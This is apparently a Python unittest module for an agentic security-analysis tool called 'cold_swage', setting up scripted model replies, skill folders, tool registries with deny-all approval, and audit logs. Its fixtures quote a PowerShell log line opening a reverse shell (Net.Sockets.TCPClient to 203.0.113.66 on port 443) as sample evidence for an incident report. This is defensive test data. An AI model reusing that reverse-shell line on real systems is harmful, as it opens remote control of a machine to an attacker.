import shutil
import tempfile
import unittest
from pathlib import Path

from cold_swage import config
from cold_swage.audit import Audit
from cold_swage.model import Reply, ScriptedModel, call
from cold_swage.policy import build_quiver
from cold_swage.runner import Runner
from cold_swage.tools import Registry, deny_all

DATA = Path(__file__).resolve().parents[1] / "cold_swage" / "data" / "operator"

REVSHELL = ("2026-11-28T15:20:11Z wks07 PowerShell EventID=4104 ScriptBlock=\"$c=New-Object "
            "Net.Sockets.TCPClient('203.0.113.66',443)")
CONNECT = "DestinationIp=203.0.113.66 DestinationPort=443 Initiated=true"
REPORT = """Summary: powershell.exe on wks07 held a reverse shell to 203.0.113.66 for hours, bypassing the proxy.
Evidence:
- [E1] "Net.Sockets.TCPClient('203.0.113.66',443)" - the script opens a raw TCP shell
- [E1] "DestinationIp=203.0.113.66 DestinationPort=443 Initiated=true" - powershell.exe connected out
Verdict: malicious
Next steps:
- [change] block 203.0.113.66 for wks07"""


def report(text=REPORT):
    return Reply(text)


def tools(*calls):
    return Reply("", list(calls))


def handoff(to, cite, *quotes, i=0):
    """Quotes are text from E1, or (id, text) pairs."""
    items = [q if isinstance(q, tuple) else ("E1", q) for q in quotes]
    return tools(call("handoff", i, summary=f"moving to {to}", next_skill=to, cite=cite,
                      evidence=[{"id": rid, "quote": q, "note": "seen"} for rid, q in items]))


class OperatorCase(unittest.TestCase):
    """Each test gets its own copy of the starter operator folder and state folder."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.root = self.tmp / "operator"
        shutil.copytree(DATA, self.root)
        self.state = self.tmp / "state"

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def add_skill(self, name, text):
        d = self.root / "skills" / name
        d.mkdir(parents=True)
        (d / "SKILL.md").write_text(text, encoding="utf-8")

    def runner(self, script, temperament="low", quiver=None, start="", reason="", approve=deny_all, shadow=False,
               **kw):
        op = config.load(self.root)
        self.assertEqual(op.problems(), [])
        t = op.levels[temperament]
        reg = Registry(op.tools, op.root, t, approve=approve, dry_run=shadow, scope=op.scope)
        q = build_quiver(op.skills, t, op.levels, reg.base(), reg.risks(), quiver, start)
        self.model = ScriptedModel(script)
        self.audit = Audit(self.state / "audit.jsonl")
        return Runner(model=self.model, registry=reg, skills=op.skills, quiver=q, core=op.core, audit=self.audit,
                      reason=reason, **kw)
